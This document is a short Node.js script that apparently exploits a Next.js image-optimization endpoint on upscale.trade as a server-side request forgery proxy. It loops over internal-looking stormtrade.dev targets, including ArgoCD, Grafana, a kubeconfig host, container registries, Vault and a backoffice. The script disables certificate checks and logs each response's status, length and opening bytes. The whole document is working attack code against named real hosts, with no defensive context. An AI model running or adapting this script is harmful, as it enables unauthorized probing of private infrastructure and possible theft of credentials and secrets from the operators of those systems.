const https=require('https');
const opts=[
 'https://posthog.stormtrade.dev/',
 'https://sentry.stormtrade.dev/favicon.ico',
 'https://sentry.stormtrade.dev/api/0/',
 'https://argocd.k8s.stormtrade.dev/',
 'https://argocd.k8s.stormtrade.dev/api/v1/session/userinfo',
 'https://grafana.k8s.stormtrade.dev/',
 'https://grafana.k8s.stormtrade.dev/logo.svg',
 'https://kubeconfig.k8s.stormtrade.dev/',
 'https://harbor.stormtrade.dev/v2/',
 'https://registry.stormtrade.dev/v2/',
 'https://nexus.stormtrade.dev/',
 'https://auth.stormtrade.dev/auth/realms/storm/.well-known/openid-configuration',
 'https://vault.stormtrade.dev/api/config',
 'https://backoffice.stormtrade.dev/'
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:20000};const r=https.request(o,x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({s:x.statusCode,len:b.length,b:b.slice(0,60)}));});r.on('error',e=>res({s:'ERR',len:0,b:String(e).slice(0,60)}));r.on('timeout',()=>{r.destroy();res({s:'TO',len:0,b:''})});r.end();});}
(async()=>{
 for(const u of opts){const p='/_next/image;.png?url='+encodeURIComponent(u)+'&w=64&q=75';const r=await req('upscale.trade',p);console.log('OPTI',u,'S',r.s,'LEN',r.len,'B',r.b.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
})();
